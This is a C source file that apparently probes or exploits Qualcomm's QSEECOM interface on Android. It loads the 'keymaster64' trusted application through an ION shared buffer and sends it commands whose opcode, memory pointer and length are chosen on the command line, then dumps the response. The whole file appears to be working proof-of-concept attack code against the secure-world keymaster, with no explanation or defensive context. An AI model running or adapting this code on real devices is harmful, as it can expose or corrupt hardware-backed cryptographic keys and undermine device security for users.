#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>
#define QSEECOM_IOCTL_LOAD_APP_REQ 0xc0549707UL
#define QSEECOM_IOCTL_SET_MEM_PARAM 0xc0189708UL
#define QSEECOM_IOCTL_SEND_CMD_REQ 0xc0209703UL
#define ION_IOC_ALLOC 0xc0184900UL
#define DMA_BUF_IOCTL_SYNC 0x40086200UL
#define ION_HEAP_QSECOM 27
#define SB_SIZE 0xa000
struct ion_allocation_data { uint64_t len; uint32_t heap_id_mask; uint32_t flags; int32_t fd; uint32_t pad; };
struct set_mem_param { int32_t ifd_data_fd; uint32_t pad; void *virt_sb_base; uint32_t sb_len; uint32_t pad2; };
struct load_img_req { uint32_t mdt_len; uint32_t img_len; int32_t ifd_data_fd; char img_name[64]; uint32_t app_arch; uint32_t app_id; };
struct send_cmd_req { void *cmd_req_buf; uint32_t cmd_req_len; uint32_t pad; void *resp_buf; uint32_t resp_len; uint32_t pad2; };
static int alloc_ion(int *sfd, void **map, size_t len, int heap){
 int ionfd=open("/dev/ion",O_RDONLY|O_CLOEXEC); if(ionfd<0){perror("ion");return -1;}
 struct ion_allocation_data a; memset(&a,0,sizeof(a)); a.len=(len+4095)&~4095; a.heap_id_mask=1u<<heap; a.fd=-1;
 if(ioctl(ionfd,ION_IOC_ALLOC,&a)<0){perror("ion alloc");close(ionfd);return -1;} close(ionfd);
 *map=mmap(NULL,a.len,PROT_READ|PROT_WRITE,MAP_SHARED,a.fd,0); if(*map==MAP_FAILED){perror("mmap");return -1;}
 uint64_t val=3; ioctl(a.fd,DMA_BUF_IOCTL_SYNC,&val); *sfd=a.fd; return 0;
}
int main(int argc,char**argv){
 const char*name=argc>1?argv[1]:"keymaster64";
 uint32_t cmd=argc>2?strtoul(argv[2],0,0):0x202;
 uint32_t ptr=argc>3?strtoul(argv[3],0,0):0x5e461000;
 uint32_t len=argc>4?strtoul(argv[4],0,0):0x1000;
 int sfd=-1; void*map=NULL;
 if(alloc_ion(&sfd,&map,SB_SIZE,ION_HEAP_QSECOM)<0) return 1;
 memset(map,0,SB_SIZE);
 int qfd=open("/dev/qseecom",O_RDWR|O_CLOEXEC); if(qfd<0){perror("qseecom");return 1;}
 struct load_img_req r; memset(&r,0,sizeof(r)); r.mdt_len=0; r.img_len=524288; r.ifd_data_fd=sfd; snprintf(r.img_name,64,"%s",name); r.app_arch=2;
 errno=0; int rc=ioctl(qfd,QSEECOM_IOCTL_LOAD_APP_REQ,&r); int e=errno;
 fprintf(stderr,"LOAD name=%s rc=%d errno=%d(%s) app_id=%u\n",name,rc,e,strerror(e),r.app_id);
 if(rc<0){close(qfd);return 1;}
 struct set_mem_param smp; memset(&smp,0,sizeof(smp)); smp.ifd_data_fd=sfd; smp.virt_sb_base=map; smp.sb_len=SB_SIZE;
 errno=0; rc=ioctl(qfd,QSEECOM_IOCTL_SET_MEM_PARAM,&smp); fprintf(stderr,"SET_MEM rc=%d errno=%d\n",rc,errno);
 uint8_t *base=map; uint8_t *req=base; uint8_t *rsp=base+0x2000;
 memset(req,0,0x1040); memset(rsp,0,0x1040);
 memcpy(req,&cmd,4); memcpy(req+4,&ptr,4); memcpy(req+8,&len,4);
 /* data buffer at +0x1000 fill pattern if cmd is 0x203 style */
 memset(base+0x1000,0x5a,0x1000);
 struct send_cmd_req sc; memset(&sc,0,sizeof(sc)); sc.cmd_req_buf=req; sc.cmd_req_len=0x1040; sc.resp_buf=rsp; sc.resp_len=0x1040;
 errno=0; rc=ioctl(qfd,QSEECOM_IOCTL_SEND_CMD_REQ,&sc); e=errno;
 fprintf(stderr,"SEND rc=%d errno=%d(%s)\n",rc,e,strerror(e));
 fprintf(stderr,"resp[0..15]=%02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x\n",rsp[0],rsp[1],rsp[2],rsp[3],rsp[4],rsp[5],rsp[6],rsp[7],rsp[8],rsp[9],rsp[10],rsp[11],rsp[12],rsp[13],rsp[14],rsp[15]);
 close(qfd); return 0;
}
